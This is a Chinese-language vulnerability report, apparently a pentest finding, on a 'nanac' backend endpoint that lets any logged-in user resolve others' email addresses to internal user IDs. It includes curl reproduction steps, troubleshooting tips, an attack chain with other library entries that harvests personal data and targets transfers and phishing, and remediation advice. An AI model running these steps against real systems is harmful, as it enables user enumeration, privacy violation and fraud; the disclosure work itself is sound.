# nanac GET /user/searchIdByEmail：登录态即可任意邮箱 → 内部 uid

## 1. 前置条件
- 目标为 nanac 系自研 Spring Boot 后端（响应为 `{"id":"...","email":"...","admin":false,...}` 这类扁平 JSON，无 Spring Security 默认错误页特征）。
- 需要一个**普通用户**的 `accessToken`（`Authorization: Bearer <token>`）。`admin:false` 即可，不要求管理员、代理或好友关系。
- 已知或猜到一个邮箱地址（可来自外部泄露名单、客服邮件、邀请记录）。
- 接口只读 GET，无写操作；实测仅少量串行请求，未见频率限制，但未做压测，不要据此断言可无限刷。

## 2. 判据（怎么确认成立）
1. `GET /user/my` 返回自己的 `id/email/admin`，`admin` 为 false → 调用者确为普通登录用户。
2. `GET /user/searchIdByEmail?email=<他人邮箱>` 返回 `200 {"id":"<uid>"}`，且 uid 非空。
3. **对账**（必做，否则可能把公开数据误判为泄露）：
   - 用被查账户**自己的** token 调 `/user/my`，其 `id` 必须等于步骤 2 返回的 uid，其 `email` 必须等于步骤 2 传入的邮箱。
   - 至少用两组互不相关的账号做交叉验证，排除"只能查自己"的假象。
4. 阴性对照：
   - 去掉 `Authorization` → `401`（本实例为 845 字节统一中文 401 页），说明接口并非匿名开放，问题是"登录后没有授权/归属校验"。
   - 查询未注册邮箱 → `200 {"id":""}`，可作为账号存在性 oracle。

## 3. 复现（curl）
```bash
T=https://<target>
TOKEN_A=<redacted_user_a_token>     # 普通用户 A
TOKEN_B=<redacted_user_b_token>     # 普通用户 B（被查对象）

# 3.1 确认 A 的身份
curl -sS -H "Authorization: Bearer $TOKEN_A" "$T/user/my"
# → 200 {"id":"<uid_A>","email":"<email_A>","admin":false,...}

# 3.2 A 查询 B 的邮箱
curl -sS -H "Authorization: Bearer $TOKEN_A" \
  "$T/user/searchIdByEmail?email=<email_B_urlencoded>"
# → 200 {"id":"<uid_B>"}

# 3.3 对账：B 自己读自己的资料
curl -sS -H "Authorization: Bearer $TOKEN_B" "$T/user/my"
# → 200 {"id":"<uid_B>","email":"<email_B>",...}  两者必须一致

# 3.4 阴性对照
curl -sS -o /dev/null -w '%{http_code}\n' "$T/user/searchIdByEmail?email=<email_B>"   # → 401
curl -sS -H "Authorization: Bearer $TOKEN_A" "$T/user/searchIdByEmail?email=no-such-zz@example.com"
# → 200 {"id":""}
```

原始请求样例：
```http
GET /user/searchIdByEmail?email=<email_B> HTTP/1.1
Host: <target>
Authorization: Bearer <redacted_user_a_token>
Accept: */*
```

## 4. 失败时的常见原因
- `401`：token 过期/被踢、少了 `Bearer ` 前缀、带了多余引号；先打 `/user/my` 验证 token 本身可用。
- `404`：路径写错。是驼峰 `searchIdByEmail`，不是 `search-id-by-email`。
- `400`：邮箱参数为空或未 URL 编码（`+`、`%` 需编码）。
- 返回 `{"id":""}`：该邮箱未注册；注意大小写/别名（Gmail 点号与 `+tag`）可能被当成不同账号。
- 某些部署在网关前还需 `X-Uid`/`domain`/`language` 等前端头，按目标前端抓包补齐即可；本实例仅需 `Authorization`。
- 若返回加密串或字段名不同（`data.id` 包装），说明是二开版本，按响应结构调整取值路径，判据（能对上被查账户自身 id）不变。

## 5. 影响与升级路径
- 把外部邮箱名单批量映射为平台内部 uid（PII 关联 / 用户枚举），并精确得到 `gift`/`transfer` 的 `toUserId`。
- 与同库条目配合：
  - `nanac-user-get-id-anon-pii-admin-flag-enum`（`GET /user/get/{id}`，零凭据按 uid 读邮箱/钱包/admin 标志）：uid → 更多 PII，且**不需要登录**。
  - `nanac-useraddress-all-login-only-bulk-pii-idor`（`/userAddress/all` 登录态翻页导出全量他人收货地址）。
  - 组合链：邮箱名单 → 本接口拿 uid → `/user/get/{id}` 补全资料 → 定位转账/礼品目标。
- 本身不直接动钱，故低危；但它把"凭据列表"变成"可被定向转账/钓鱼的账号集合"，是社工与欺诈的前置。

## 6. 修复建议
- `/user/searchIdByEmail` 不应面向普通用户开放；若业务确有需要（如转账前校验收款人），应返回模糊化标识（昵称末位、邮箱掩码），并限制为"曾与我有过交易/好友关系"的对象。
- 增加按调用者的查询配额与异常检测；不存在的邮箱返回与存在邮箱一致的响应形状，避免存在性 oracle。